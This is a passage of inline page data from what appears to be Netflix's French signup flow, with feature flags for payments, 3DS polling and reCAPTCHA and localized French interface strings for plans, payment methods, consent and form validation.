                "netflix.ui.signup.simplicity.log_signup_customization_fallback": true,
                "netflix.ui.signup.simplesilver.log_signup_customization_fallback": true,
                "enable.threatmetrix.debug": true,
                "enable.threatmetrix.onload.timeout": 6000,
                "netflix.ui.signup.quicksilver.iosAdTrackingEnabled": true,
                "netflix.ui.signup.inapp.androidAdTrackingDisabled": null,
                "netflix.ui.signup.adtech.descriptiveOrderFinalReferrer": true,
                "netflix.ui.signup.adtech.descriptiveOrderFinalPlanTypes": [
                  "ADS",
                  "STANDARD",
                  "PREMIUM",
                  "MOBILE",
                  "BASIC",
                ],
                "netflix.ui.ads.help.link":
                  "https:\x2F\x2Fhelp.netflix.com\x2Fnode\x2F126831",
                "netflix.ui.signup.live.events.disclaimer.enabled": true,
                "web.ui.gpx-payments.disableFormStatusDisplay": null,
                "enable.emvco3ds.sandbox.attribute": true,
                "emvco3ds.limit.onload.events": true,
                "enable.emvco3ds.debugging": true,
                "enable.emvco3ds.debug.features": null,
                "netflix.ui.vat.disclaimer.help.center.link":
                  "https:\x2F\x2Fhelp.netflix.com\x2Fsupport\x2F24926",
                "web.ui.client.support.help.url.device.compatibility":
                  "https:\x2F\x2Fhelp.netflix.com\x2Fen\x2Fnode\x2F134299",
                "gx.payments.input.events.disabled": null,
                "enable.emvco3ds.post.guard": null,
                "emvco3ds.rreq.pushy.enabled": null,
                "emvco3ds.rreq.polling.enabled": true,
                "emvco3ds.rreq.polling.for.all": null,
                "emvco3ds.rreq.polling.interval": 3000,
                "emvco3ds.rreq.polling.initial.delay": 15000,
                "emvco3ds.rreq.polling.max.attempts": 82,
                "emvco3ds.rreq.polling.backoff.factor": 1.02,
                "emvco3ds.rreq.polling.log.refetch": true,
                "emvco3ds.rreq.polling.acs.exclusions": null,
                "emvco3ds.rreq.polling.completion.delay": null,
                "payment.form.upi.progressiveReveal.enabled": null,
                "payment.form.goCardless.progressiveReveal.enabled": null,
                "netflix.ui.signup.updateFieldsAfterError.disabled": null,
                "web.ui.signup.usernav.mode.mismatch.redirect.enabled": true,
                "web.ui.signup.usernav.redirect.enabled": true,
                "netflix.ui.signup.reloadCurrentRoute.enabled": [
                  "\x2Fsignup\x2Fpassword",
                ],
                "netflix.ui.recaptcha.loosen.collection.validations": true,
                "netflix.ui.recaptcha.collection.onsubmit": true,
                "netflix.ui.moneyball.lane.orchestration.disabled": null,
                "web.clcs.current.member.upi.update.enabled": true,
                "web.clcs.current.member.card.update.enabled": true,
                "web.clcs.current.member.paypal.update.enabled": true,
                "web.clcs.current.member.schufa.update.enabled": true,
                "web.clcs.current.member.cash.update.enabled": true,
                "web.clcs.current.member.mobile.wallet.update.enabled": true,
                "web.clcs.current.member.ideal.update.enabled": true,
                "web.clcs.current.member.dcb.update.enabled": true,
                "web.clcs.current.member.kplus.update.enabled": true,
                "web.clcs.current.member.mpi.update.enabled": null,
                "web.ui.signup.falcor.client.timeout.ms": 30000,
              },
            },
            i18nStrings: {
              data: {
                "common\x2FtermsOfUse": {
                  "tou.recaptcha.disclosure_v3":
                    'Les\x20informations\x20collect\u00E9es\x20par\x20Google\x20reCAPTCHA\x20sont\x20soumises\x20aux\x20\x3Ca\x20href\x3D"https:\x2F\x2Fpolicies.google.com\x2Fprivacy"\x20id\x3D"recaptcha-privacy-link"\x20data-uia\x3D"recaptcha-privacy-link"\x20target\x3D"_blank"\x3ER\u00E8gles\x20de\x20confidentialit\u00E9\x3C\x2Fa\x3E\x20et\x20\x3Ca\x20href\x3D"https:\x2F\x2Fpolicies.google.com\x2Fterms"\x20id\x3D"recaptcha-tos-link"\x20data-uia\x3D"recaptcha-tos-link"\x20target\x3D"_blank"\x3EConditions\x20d\x27utilisation\x3C\x2Fa\x3E\x20de\x20Google,\x20et\x20sont\x20utilis\u00E9es\x20pour\x20fournir,\x20maintenir\x20et\x20am\u00E9liorer\x20le\x20service\x20reCAPTCHA,\x20ainsi\x20qu\x27\u00E0\x20des\x20fins\x20de\x20s\u00E9curit\u00E9\x20g\u00E9n\u00E9rale\x20\x28elles\x20ne\x20sont\x20pas\x20utilis\u00E9es\x20pour\x20les\x20publicit\u00E9s\x20personnalis\u00E9es\x20par\x20Google\x29.',
                  "4re3\x2Fs": "En\x20savoir\x20plus.",
                  eSuFS3:
                    "Cette\x20page\x20est\x20prot\u00E9g\u00E9e\x20par\x20Google\x20reCAPTCHA\x20pour\x20nous\x20assurer\x20que\x20vous\x20n\x27\u00EAtes\x20pas\x20un\x20robot.",
                },
                "core\x2Fnfse-v2": {
                  "nfse.header": "Un\x20probl\u00E8me\x20est\x20survenu.",
                  "nfse.body":
                    "D\u00E9sol\u00E9s,\x20nous\x20rencontrons\x20des\x20difficult\u00E9s\x20avec\x20votre\x20demande.\x20Un\x20vaste\x20choix\x20de\x20programmes\x20vous\x20attend\x20sur\x20la\x20page\x20d\x27accueil.",
                  ctaButtonHome: "Accueil\x20Netflix",
                  ctaButtonHelp: "En\x20savoir\x20plus",
                  errorCode:
                    "Code\x20d\x27erreur\u00A0:\x20\x3Cstrong\x3E{errorCode}\x3C\x2Fstrong\x3E",
                  imageSource: "DE\x20\x3Cstrong\x3E{title}\x3C\x2Fstrong\x3E",
                  imageSourceNailedIt:
                    "C\u2019EST\x20DU\x20G\u00C2TEAU\u00A0\x21\x20USA",
                },
                "common\x2Fcommon": {
                  price_month_after_credit:
                    "{planPrice}\x2Fmois{planPricePreTax,\x20select,\x20true\x20{\u00A0\x28\x3Cnobr\x3Ehors\x20taxe\x3C\x2Fnobr\x3E\x29}\x20other\x20{}}{hasBalance,\x20select,\x20true\x20{\u00A0apr\u00E8s\x20\u00E9puisement\x20du\x20cr\u00E9dit}\x20other\x20{}}",
                },
                "signup\x2Fsimplicity\x2Fpayment": {
                  label_change_plan: "Changer",
                  title_setup_mop_paypalDisplayStringId_20210517:
                    "Configurez\x20votre\x20paiement\x20via\x20PayPal",
                  label_paypal_desc:
                    "Pour\x20terminer\x20l\x27inscription,\x20cliquez\x20sur\x20le\x20bouton\x20\x3Cb\x3EContinuer\x20vers\x20PayPal\x3C\x2Fb\x3E\x20et\x20identifiez-vous\x20sur\x20PayPal\x20avec\x20votre\x20adresse\x20e-mail\x20et\x20votre\x20mot\x20de\x20passe.",
                  label_paypal_desc_update_mop:
                    "Cliquez\x20sur\x20le\x20bouton\x20\x3Cb\x3EContinuer\x20vers\x20PayPal\x3C\x2Fb\x3E\x20et\x20identifiez-vous\x20sur\x20PayPal\x20avec\x20votre\x20adresse\x20e-mail\x20et\x20votre\x20mot\x20de\x20passe.",
                  label_send_sms_code_notice:
                    "Nous\x20vous\x20enverrons\x20un\x20code\x20par\x20SMS\x20pour\x20v\u00E9rifier\x20ce\x20num\u00E9ro.",
                  label_mobileWallet_header_default_v2:
                    "Configurez\x20votre\x20portefeuille",
                  label_mobileWallet_header_v2:
                    "Configurez\x20{paymentProvider}",
                  label_mobileWallet_multiSelect:
                    "S\u00E9lectionnez\x20un\x20portefeuille",
                  title_setup_mop_creditOrDebitCardDisplayStringId_20210517:
                    "Configurez\x20votre\x20carte\x20de\x20paiement",
                  title_setup_mop_giftDisplayStringId_v2:
                    "Saisissez\x20votre\x20code\x20cadeau",
                  title_setup_mop_deDebitOption:
                    "Configurez\x20votre\x20pr\u00E9l\u00E8vement\x20automatique.",
                  label_dcb_details_pre_and_postpaid_v2:
                    "Votre\x20num\u00E9ro\x20sera\x20\u00E9galement\x20utilis\u00E9\x20en\x20cas\x20d\x27oubli\x20de\x20votre\x20mot\x20de\x20passe\x20ou\x20pour\x20des\x20messages\x20importants\x20\u00E0\x20propos\x20de\x20votre\x20compte.\x20Des\x20frais\x20de\x20SMS\x20peuvent\x20s\x27appliquer.",
                  label_dcb_details_update_v3:
                    "Des\x20frais\x20de\x20SMS\x20peuvent\x20s\x27appliquer.",
                  button_change_payment_method:
                    "Changer\x20de\x20mode\x20de\x20paiement",
                  label_add_mop:
                    "Ajouter\x20un\x20autre\x20mode\x20de\x20paiement",
                },
                "_a\x2Fsignup_simplicity": {
                  "KZwP\x2Bq": "Changer\x20d\x27offre",
                  vraWev: "V\u00E9rifiez\x20votre\x20carte",
                  mdFefp:
                    'Seules\x20les\x20personnes\x20qui\x20vivent\x20avec\x20vous\x20peuvent\x20utiliser\x20votre\x20compte.\x20Ajoutez\x20un\x20abonn\u00E9\x20suppl\u00E9mentaire\x20avec\x20une\x20offre\x20Standard\x20ou\x20jusqu\x27\u00E0\x20deux\x20abonn\u00E9s\x20suppl\u00E9mentaires\x20avec\x20une\x20offre\x20Premium.\x20\x3Ca\x20href\x3D"{learnMoreLink}"\x20target\x3D"_blank"\x3EEn\u00A0savoir\u00A0plus\x3C\x2Fa\x3E.',
                  umAfBR:
                    '\x3Ca\x20href\x3D"{learnMoreLink}"\x20target\x3D"_blank"\x3EEn\x20savoir\x20plus\x20sur\x20l\x27offre\x20avec\x20pub\x3C\x2Fa\x3E.\x20Si\x20vous\x20s\u00E9lectionnez\x20une\x20offre\x20avec\x20pub,\x20nous\x20vous\x20demanderons\x20de\x20fournir\x20votre\x20date\x20de\x20naissance\x20pour\x20personnaliser\x20les\x20publicit\u00E9s,\x20ainsi\x20qu\x27\u00E0\x20d\x27autres\x20fins\x20conformes\x20\u00E0\x20la\x20\x3Ca\x20href\x3D"{PRIVACY_URL}"\x20target\x3D"_blank"\x3ED\u00E9claration\x20de\x20confidentialit\u00E9\x3C\x2Fa\x3E\x20de\x20Netflix.',
                  "dc\x2BT\x2BK": "Abonnement\x20mensuel",
                  kGTjSj: "R\u00E9solution",
                  OpBkZ1: "Appareils\x20pris\x20en\x20charge",
                  V8oLUt: "Compris",
                  pTb2c1: "Non\x20compris",
                  YmBwrw: "4K\x20\x28Ultra\x20HD\x29\x20\x2B\x20HDR",
                  "1tvEc6": "1080p\x20\x28Full\x20HD\x29",
                  tPjluE: "720p\x20\x28HD\x29",
                  U6SCpk: "TV,\x20ordinateur,\x20smartphone,\x20tablette",
                  "WJx\x2BHX": "Ordinateur,\x20smartphone,\x20tablette",
                  "9N0\x2B33": "Smartphone,\x20tablette",
                  b8jkIC: "Moins\x20que\x20ce\x20que\x20vous\x20pensez",
                  N9ihne:
                    "Nous\x20vous\x20enverrons\x20un\x20code\x20par\x20SMS\x20pour\x20v\u00E9rifier\x20ce\x20num\u00E9ro.\x20Des\x20frais\x20de\x20SMS\x20peuvent\x20s\x27appliquer.",
                  k59bJr:
                    "Saisissez\x20votre\x20num\u00E9ro\x20de\x20mobile\x20{paymentProvider}.",
                  LSl5di:
                    "Veuillez\x20saisir\x20une\x20c\u00E9dula\x20de\x20ciudadania\x20valide.",
                  "pYc\x2Fvt": "Cedula\x20de\x20ciudadania",
                  ClwPqG: "Documento\x20nacional\x20de\x20identidad",
                  S8RzZL: "Audio\x20spatial",
                  "4daSZn":
                    "Nombre\x20d\x27appareils\x20autoris\u00E9s\x20pour\x20le\x20t\u00E9l\u00E9chargement",
                  DtlZp3: "Nom\x20figurant\x20sur\x20la\x20carte",
                  kHZ2JK: "Saisissez\x20vos\x20informations\x20de\x20paiement",
                  "0hNxEe": "Configurez\x20UPI\x20AutoPay",
                  SIUMDA: "S\u00E9lectionnez\x20votre\x20application\x20UPI",
                  "6jSFGM":
                    "Vous\x20pouvez\x20modifier\x20ce\x20paiement\x20r\u00E9current\x20\u00E0\x20tout\x20moment\x20dans\x20vos\x20param\u00E8tres.",
                  fPI0g5:
                    "Configurez\x20votre\x20pr\u00E9l\u00E8vement\x20automatique\x20iDEAL",
                  eSqoGW:
                    "Pour\x20terminer\x20de\x20vous\x20abonner,\x20cliquez\x20sur\x20\x3Cstrong\x3EActiver\x20l\x27abonnement\x20payant\x3C\x2Fstrong\x3E.\x20On\x20vous\x20redirigera\x20vers\x20une\x20page\x20vous\x20permettant\x20de\x20s\u00E9lectionner\x20votre\x20banque\x20et\x20de\x20proc\u00E9der\x20au\x20paiement\x20dans\x20l\x27appli\x20de\x20votre\x20banque.",
                  n0QWR3:
                    "En\x20cliquant\x20sur\x20\x3Cstrong\x3EEnregistrer\x3C\x2Fstrong\x3E,\x20vous\x20acc\u00E9derez\x20\u00E0\x20une\x20page\x20vous\x20permettant\x20de\x20s\u00E9lectionner\x20votre\x20banque\x20et\x20de\x20proc\u00E9der\x20au\x20paiement\x20dans\x20l\x27appli\x20de\x20votre\x20banque.",
                  BdPZjK:
                    "Le\x20cryptogramme\x20\x28CVV\x29\x20de\x20votre\x20carte\x20correspond\x20au\x20num\u00E9ro\x20\u00E0\x203\u00A0ou\x204\u00A0chiffres\x20situ\u00E9\x20au\x20recto\x20ou\x20au\x20verso\x20de\x20la\x20carte.",
                  aY43S9: "AAAA",
                  iNVeys: "MM",
                  Tb1FDp: "JJ",
                  jnRcBv: "Date\x20de\x20naissance",
                  VasK9K:
                    "Veuillez\x20saisir\x20votre\x20date\x20de\x20naissance.",
                  jE7479:
                    "Assurez-vous\x20que\x20votre\x20jour\x20de\x20naissance\x20est\x20compris\x20entre\x20{minValue}\x20et\x20{maxValue}.",
                  aLOuMQ:
                    "Assurez-vous\x20que\x20votre\x20mois\x20de\x20naissance\x20est\x20compris\x20entre\x20{minValue}\x20et\x20{maxValue}.",
                  QHucre:
                    "Assurez-vous\x20que\x20votre\x20ann\u00E9e\x20de\x20naissance\x20est\x20comprise\x20entre\x20{minValue}\x20et\x20{maxValue}.",
                  d4MFqa:
                    "Mode\x20de\x20traitement\x20pr\u00E9f\u00E9r\u00E9\x20pour\x20le\x20paiement",
                  bpd0KS: "Comment\x20trouver\x20mon\x20ID\x20UPI\u00A0\x3F",
                  tqewFG: "ID\u00A0UPI",
                  uV3tJK: "Trouvez\x20votre\x20ID\x20UPI",
                  SPQE4j:
                    "Ouvrez\x20l\x27application\x20associ\u00E9e\x20\u00E0\x20votre\x20ID\u00A0UPI.",
                  GWfUgS:
                    "Acc\u00E9dez\x20\u00E0\x20votre\x20profil\x20ou\x20au\x20menu\x20des\x20param\u00E8tres.",
                  "dL\x2Bv\x2F1":
                    'Trouvez\x20votre\x20ID\x20sous\x20l\x27intitul\u00E9\x20"ID\x20UPI".',
                  qQLITm:
                    "Copiez\x20votre\x20ID\x20UPI,\x20puis\x20collez-le\x20sur\x20la\x20page\u00A0Netflix\x20pour\x20finaliser\x20la\x20configuration\x20du\x20paiement.",
                  "U9Put\x2F": "Changer\x20de\x20mode\x20de\x20paiement",
                  n2dVVR: "Retirer\x20le\x20mode\x20de\x20paiement",
                  WaguXX:
                    'Oui,\x20je\x20consens\x20\u00E0\x20la\x20collecte\x20et\x20\u00E0\x20l\x27utilisation\x20de\x20mes\x20donn\u00E9es\x20personnelles\x20conform\u00E9ment\x20\u00E0\x20la\x20\x3Ca\x20href\x3D"https:\x2F\x2Fhelp.netflix.com\x2Flegal\x2Fprivacy"\x20target\x3D"_blank"\x20rel\x3D"noopener\x20noreferrer"\x3ED\u00E9claration\x20de\x20confidentialit\u00E9\x3C\x2Fa\x3E.\x20\x3Ca\x20href\x3D"https:\x2F\x2Fhelp.netflix.com\x2Flegal\x2Fkr-processing-details"\x20target\x3D"_blank"\x20rel\x3D"noopener\x20noreferrer"\x3E\x28D\u00E9tails\x29\x3C\x2Fa\x3E',
                  DZqmb8:
                    'Oui,\x20je\x20consens\x20\u00E0\x20la\x20collecte\x20et\x20\u00E0\x20l\x27utilisation\x20de\x20mes\x20donn\u00E9es\x20personnelles\x20conform\u00E9ment\x20\u00E0\x20la\x20\x3Ca\x20href\x3D"https:\x2F\x2Fhelp.netflix.com\x2Flegal\x2Fprivacy"\x20target\x3D"_blank"\x20rel\x3D"noopener\x20noreferrer"\x3ED\u00E9claration\x20de\x20confidentialit\u00E9\x3C\x2Fa\x3E.\x20\x3Ca\x20href\x3D"https:\x2F\x2Fhelp.netflix.com\x2Flegal\x2Fkr-processing-details"\x20target\x3D"_blank"\x20rel\x3D"noopener\x20noreferrer"\x3E\x28D\u00E9tails\x29\x3C\x2Fa\x3E',
                  y1WhQk: "Votre\x20nouveau\x20mot\x20de\x20passe",
                  "Eli\x2FMg": "Votre\x20nouvelle\x20adresse\x20e-mail",
                },
                "\x40nf-web-ui\x2Fshakti-strings": {
                  "J\x2F32XA":
                    '\x3Cs\x3E{postOfferPlanPrice}\x3C\x2Fs\x3E\x20{offerPlanPrice}\x20\x3Cspan\x20style\x3D"white-space:\x20nowrap"\x3Ele\x20premier\x20mois\x3C\x2Fspan\x3E{planPricePreTax,\x20select,\x20true\x20{\u00A0\x28\x3Cnobr\x3Ehors\x20taxe\x3C\x2Fnobr\x3E\x29}\x20other\x20{}}',
                  "8tr3PL":
                    "Tarif\x20d\x27origine\u00A0:\x20{postOfferPlanPrice}.\x20Tarif\x20de\x20l\x27offre\x20sp\u00E9ciale\u00A0:\x20{offerPlanPrice}\x20pour\x20le\x20premier\x20mois.",
                  "2sTV08":
                    'puis\x20renouvellement\x20automatique\x20\u00E0\x20{postOfferPlanPrice}\x2F\x3Cspan\x20style\x3D"display:\x20inline-block"\x3Emois\x3C\x2Fspan\x3E{planPricePreTax,\x20select,\x20true\x20{\u00A0\x28\x3Cnobr\x3Ehors\x20taxe\x3C\x2Fnobr\x3E\x29}\x20other\x20{}}',
                  "7bPpsV":
                    "puis\x20{postOfferPlanPrice}\x2Fmois{planPricePreTax,\x20select,\x20true\x20{\u00A0\x28\x3Cnobr\x3Ehors\x20taxe\x3C\x2Fnobr\x3E\x29}\x20other\x20{}}",
                  yLY4I7:
                    'Si\x20vous\x20s\u00E9lectionnez\x20une\x20offre\x20avec\x20pub,\x20nous\x20vous\x20demanderons\x20de\x20fournir\x20votre\x20date\x20de\x20naissance\x20pour\x20personnaliser\x20les\x20publicit\u00E9s,\x20ainsi\x20qu\x27\u00E0\x20d\x27autres\x20fins\x20conformes\x20\u00E0\x20la\x20\x3Ca\x20href\x3D"{privacyStatementUrl}"\x20target\x3D"_blank"\x3ED\u00E9claration\x20de\x20confidentialit\u00E9\x3C\x2Fa\x3E\x20de\x20Netflix.\x20Il\x20est\x20possible\x20de\x20regarder\x20Netflix\x20avec\x20notre\x20offre\x20avec\x20pub\x20sur\x20la\x20plupart\x20des\x20appareils\x20disposant\x20des\x20derni\u00E8res\x20mises\x20\u00E0\x20jour.\x20V\u00E9rifiez\x20\x3Ca\x20href\x3D"{deviceCompatibilityLink}"\x20target\x3D"_blank"\x3Eici\x3C\x2Fa\x3E\x20la\x20compatibilit\u00E9\x20de\x20votre\x20appareil.',
                  "ihl\x2Byu":
                    "Les\x20\u00E9v\u00E9nements\x20en\x20direct\x20{hasTf1Content,\x20select,\x20true\x20{et\x20les\x20programmes\x20TF1\x2B\x20}\x20other{}}sont\x20compris\x20dans\x20chaque\x20offre\x20Netflix\x20et\x20contiennent\x20des\x20publicit\u00E9s.",
                  fCa6nc: "Oui",
                  Kuq5Yz:
                    "\x3Cb\x3E{formattedDiscountedPrice}\x20\x3Cs\x3E{planPrice}\x3C\x2Fs\x3E\x3C\x2Fb\x3E",
                  f70POA:
                    "\x3Cb\x3E{formattedDiscountedPrice}\x20\x3Cs\x3E{planPrice}\x3C\x2Fs\x3E\x3Cbr\x3E\x28hors\x20taxe\x29\x3C\x2Fb\x3E",
                  YIHF1r:
                    "Nous\x20allons\x20vous\x20diriger\x20vers\x20\x3Cb\x3EPayPal\x3C\x2Fb\x3E\x20pour\x20finaliser\x20votre\x20paiement.",
                  q8qWZ3:
                    "Pour\x20terminer\x20l\x27inscription,\x20cliquez\x20sur\x20le\x20bouton\x20\x3Cb\x3EContinuer\x20vers\x20PayPal\x3C\x2Fb\x3E\x20et\x20identifiez-vous\x20sur\x20PayPal\x20avec\x20votre\x20adresse\x20e-mail\x20et\x20votre\x20mot\x20de\x20passe.",
                  ctuAFC:
                    "Cliquez\x20sur\x20le\x20bouton\x20\x3Cb\x3EContinuer\x20vers\x20PayPal\x3C\x2Fb\x3E\x20et\x20identifiez-vous\x20sur\x20PayPal\x20avec\x20votre\x20adresse\x20e-mail\x20et\x20votre\x20mot\x20de\x20passe.",
                  YndZbE:
                    "Configurez\x20la\x20facturation\x20via\x20votre\x20op\u00E9rateur\x20mobile",
                  "1NiiwI":
                    "S\u00E9lectionnez\x20un\x20op\u00E9rateur\x20mobile",
                  o2HTwN:
                    "Votre\x20abonnement\x20Netflix\x20sera\x20ajout\u00E9\x20\u00E0\x20votre\x20facture\x20de\x20t\u00E9l\u00E9phone\x20mobile.",
                  zSBtsN:
                    "On\x20vous\x20redirigera\x20vers\x20votre\x20op\u00E9rateur\x20mobile\x20pour\x20finaliser\x20votre\x20paiement.",
                  p2SgM2:
                    "On\x20vous\x20redirigera\x20vers\x20votre\x20op\u00E9rateur\x20mobile\x20pour\x20finaliser\x20votre\x20paiement.\x20Aucuns\x20frais\x20ne\x20vous\x20seront\x20factur\u00E9s.",
                  "z1e\x2Bnk":
                    "Nous\x20vous\x20redirigerons\x20vers\x20\x3Cb\x3E{paymentProvider}\x3C\x2Fb\x3E\x20pour\x20finaliser\x20votre\x20paiement.",
                  WCkXK5:
                    "Nous\x20vous\x20redirigerons\x20vers\x20\x3Cb\x3E{paymentProvider}\x3C\x2Fb\x3E\x20pour\x20configurer\x20votre\x20paiement.\x20Aucuns\x20frais\x20ne\x20vous\x20seront\x20factur\u00E9s.",
                  KKGMHG:
                    "Obtenez\x20votre\x20code\x20de\x20r\u00E9f\u00E9rence\x20{paymentProvider}",
                  fqy9j1:
                    "Nous\x20enverrons\x20votre\x20code\x20\u00E0\x20ce\x20num\u00E9ro\x20de\x20t\u00E9l\u00E9phone.",
                  n4sBQr:
                    "Veuillez\x20saisir\x20un\x20documento\x20nacional\x20de\x20identidad\x20valide.",
                  "7eUIob":
                    "Mettez\x20\u00E0\x20jour\x20vos\x20informations\x20de\x20paiement",
                  "7UWlCr":
                    "Mettez\x20\u00E0\x20jour\x20votre\x20pr\u00E9l\u00E8vement\x20automatique\x20iDEAL.",
                  "w9fH\x2Fv": "Configurez\x20Pix\x20Autom\u00E1tico",
                  "xK9H\x2Fs":
                    "Mettez\x20\u00E0\x20jour\x20votre\x20mode\x20de\x20paiement\x20Pix\x20Autom\u00E1tico",
                  vKyeDz: "Saisissez\x20votre\x20num\u00E9ro\u00A0CPF.",
                  egkgYF:
                    "Saisissez\x20vos\x20d\u00E9tails\x20de\x20paiement\x20et\x20de\x20facturation",
                  pQvLMA: "Configurez\x20Payconiq\x20by\x20Bancontact",
                  MWHVNO:
                    "Configurez\x20le\x20pr\u00E9l\u00E8vement\x20automatique",
                  CLTDhs: "S\u00E9lectionnez\x20votre\x20banque",
                  "2kOZyD":
                    "Nous\x20allons\x20vous\x20rediriger\x20vers\x20\x3Cb\x3E{BANK_NAME}\x3C\x2Fb\x3E\x20pour\x20finaliser\x20la\x20configuration\x20de\x20votre\x20paiement.",
                  Jjdnmd: "Veuillez\x20s\u00E9lectionner\x20une\x20banque",
                  mMOI6x:
                    "{pageText}\x20{includePasswordRecoveryConsent,\x20select,\x20true\x20{Votre\x20num\u00E9ro\x20sera\x20aussi\x20utilis\u00E9\x20en\x20cas\x20d\x27oubli\x20de\x20votre\x20mot\x20de\x20passe\x20et\x20pour\x20des\x20messages\x20importants\x20concernant\x20votre\x20compte.\x20}\x20other\x20{}}Des\x20frais\x20de\x20SMS\x20peuvent\x20s\x27appliquer.",
                  D5EStn: "CPF",
                  EwM0Oy:
                    "Veuillez\x20saisir\x20un\x20num\u00E9ro\u00A0CPF\x20valide.",
                  DuVsKv: "Le\x20CPF\x20est\x20obligatoire.",
                  "pTk\x2BQ4": "D\u00E9tails\x20de\x20facturation",
                  fywUHR: "CEP\x20\x28code\x20postal\x29",
                  "3yVu72": "Veuillez\x20saisir\x20un\x20CEP\x20valide.",
                  "nm\x2F0cO": "Le\x20CEP\x20est\x20obligatoire.",
                  o9PTyJ: "Je\x20ne\x20connais\x20pas\x20mon\x20CEP",
                  "\x2BSg\x2BMn":
                    "{type,\x20select,\x20phone\x20{Le\x20num\u00E9ro\x20de\x20mobile}\x20email\x20{L\x27adresse\x20e-mail}\x20other\x20{L\x27adresse\x20e-mail\x20ou\x20le\x20num\u00E9ro\x20de\x20mobile}}\x20doit\x20comporter\x20entre\x20{minLength}\x20et\x20{maxLength}\u00A0caract\u00E8res.",
                  CXfkvZ:
                    "{type,\x20select,\x20phone\x20{Un\x20num\u00E9ro\x20de\x20mobile}\x20email\x20{Une\x20adresse\x20e-mail}\x20other\x20{Une\x20adresse\x20e-mail\x20ou\x20un\x20num\u00E9ro\x20de\x20mobile}}\x20est\x20obligatoire.",
                  GjXt8B:
                    "Veuillez\x20saisir\x20{type,\x20select,\x20phone\x20{un\x20num\u00E9ro\x20de\x20mobile}\x20email\x20{une\x20adresse\x20e-mail}\x20other\x20{une\x20adresse\x20e-mail\x20ou\x20un\x20num\u00E9ro\x20de\x20mobile}}.",
                  fZMrg6:
                    "{type,\x20select,\x20phone\x20{Le\x20num\u00E9ro\x20de\x20mobile}\x20email\x20{L\x27adresse\x20e-mail}\x20other\x20{L\x27adresse\x20e-mail\x20ou\x20le\x20num\u00E9ro\x20de\x20mobile}}\x20doit\x20comporter\x20entre\x20{minLength}\x20et\x20{maxLength}\u00A0caract\u00E8res.",
                  XSzG66:
                    "{type,\x20select,\x20phone\x20{Num\u00E9ro\x20de\x20mobile}\x20email\x20{Adresse\x20e-mail}\x20other\x20{Adresse\x20e-mail\x20ou\x20num\u00E9ro\x20de\x20mobile}}",
                  EO0uLC:
                    "Adresse\x20e-mail\x20ou\x20num\u00E9ro\x20de\x20mobile",
                  Ew0ayE:
                    "L\x27adresse\x20e-mail\x20ou\x20le\x20num\u00E9ro\x20de\x20mobile\x20doit\x20comporter\x20entre\u00A0{minLength}\x20et\x20{maxLength}\u00A0caract\u00E8res.",
                  WRhtRh:
                    "L\x27adresse\x20e-mail\x20ou\x20le\x20num\u00E9ro\x20de\x20mobile\x20est\x20obligatoire.",
                  KTXiab:
                    "Veuillez\x20saisir\x20une\x20adresse\x20e-mail\x20ou\x20un\x20num\u00E9ro\x20de\x20mobile\x20valide.",
                  RpRXe3: "Adresse\x20e-mail",
                  bgnafY: "Nom\x20complet\x20-\x20Compte\x20-\x20Netflix",
                  G52Oat:
                    "Verrouillage\x20de\x20profil\x20du\x20compte\x20\u2013\x20Ajout\x20d\x27un\x20PIN\x20\u2013\x20Netflix",
                },
                "signup\x2Fads": {
                  "6mXEyc":
                    'Dans\x20une\x20offre\x20avec\x20pub,\x20la\x20grande\x20majorit\u00E9\x20de\x20nos\x20films\x20et\x20s\u00E9ries\x20est\x20disponible.\x20Seuls\x20quelques\x20programmes\x20ne\x20le\x20sont\x20pas\x20en\x20raison\x20de\x20restrictions\x20li\u00E9es\x20aux\x20licences.\x20\x3Ca\x20href\x3D"{learnMoreLink}"\x20target\x3D"_blank"\x3EEn\x20savoir\x20plus\x20sur\x20les\x20offres\x20avec\x20pub.\x3C\x2Fa\x3E',
                  content_parity_not_reached_restriction_v2:
                    'Si\x20vous\x20s\u00E9lectionnez\x20une\x20offre\x20avec\x20pub,\x20vous\x20verrez\x20quelques\x20spots\x20publicitaires.\x20Dans\x20une\x20offre\x20avec\x20pub,\x20la\x20grande\x20majorit\u00E9\x20de\x20nos\x20films\x20et\x20s\u00E9ries\x20est\x20disponible.\x20Seuls\x20quelques\x20programmes\x20ne\x20le\x20sont\x20pas\x20en\x20raison\x20de\x20restrictions\x20li\u00E9es\x20aux\x20licences.\x20\x3Ca\x20href\x3D"{learnMoreLink}"\x20target\x3D"_blank"\x3EEn\x20savoir\x20plus\x20sur\x20les\x20offres\x20avec\x20pub.\x3C\x2Fa\x3E',
                  "8qqiES": "Voir\x20toutes\x20les\x20offres",
                  "VOQa\x2BE":
                    "Seules\x20les\x20personnes\x20qui\x20vivent\x20avec\x20vous\x20peuvent\x20utiliser\x20votre\x20compte.\x20Regardez\x20Netflix\x20en\x20simultan\u00E9\x20sur\x204\u00A0appareils\x20diff\u00E9rents\x20avec\x20l\x27offre\x20Premium,\x20sur\x202\x20avec\x20les\x20offres\x20Standard\x20ou\x20Standard\x20avec\x20pub,\x20et\x20sur\x201\x20avec\x20l\x27offre\x20Essentiel.",
                  "6hRNqH":
                    'Seules\x20les\x20personnes\x20qui\x20vivent\x20avec\x20vous\x20peuvent\x20utiliser\x20votre\x20compte.\x20Ajoutez\x20un\x20abonn\u00E9\x20suppl\u00E9mentaire\x20avec\x20une\x20offre\x20Standard\x20ou\x20jusqu\x27\u00E0\x20deux\x20abonn\u00E9s\x20suppl\u00E9mentaires\x20avec\x20une\x20offre\x20Premium.\x20\x3Ca\x20href\x3D"{learnMoreLink}"\x20target\x3D"_blank"\x3EEn\x20savoir\x20plus\x3C\x2Fa\x3E.\x20Regardez\x20Netflix\x20en\x20simultan\u00E9\x20sur\x204\u00A0appareils\x20diff\u00E9rents\x20avec\x20l\x27offre\x20Premium,\x20sur\x202\x20avec\x20les\x20offres\x20Standard\x20ou\x20Standard\x20avec\x20pub,\x20et\x20sur\x201\x20avec\x20l\x27offre\x20Essentiel.',
                  wNY8JS:
                    "Seules\x20les\x20personnes\x20qui\x20vivent\x20avec\x20vous\x20peuvent\x20utiliser\x20votre\x20compte.\x20Regardez\x20Netflix\x20en\x20simultan\u00E9\x20sur\x204\u00A0appareils\x20diff\u00E9rents\x20avec\x20l\x27offre\x20Premium\x20et\x20sur\x202\u00A0appareils\x20diff\u00E9rents\x20avec\x20les\x20offres\x20Standard\x20et\x20Standard\x20avec\x20pub.",
                  "4LN8Yp":
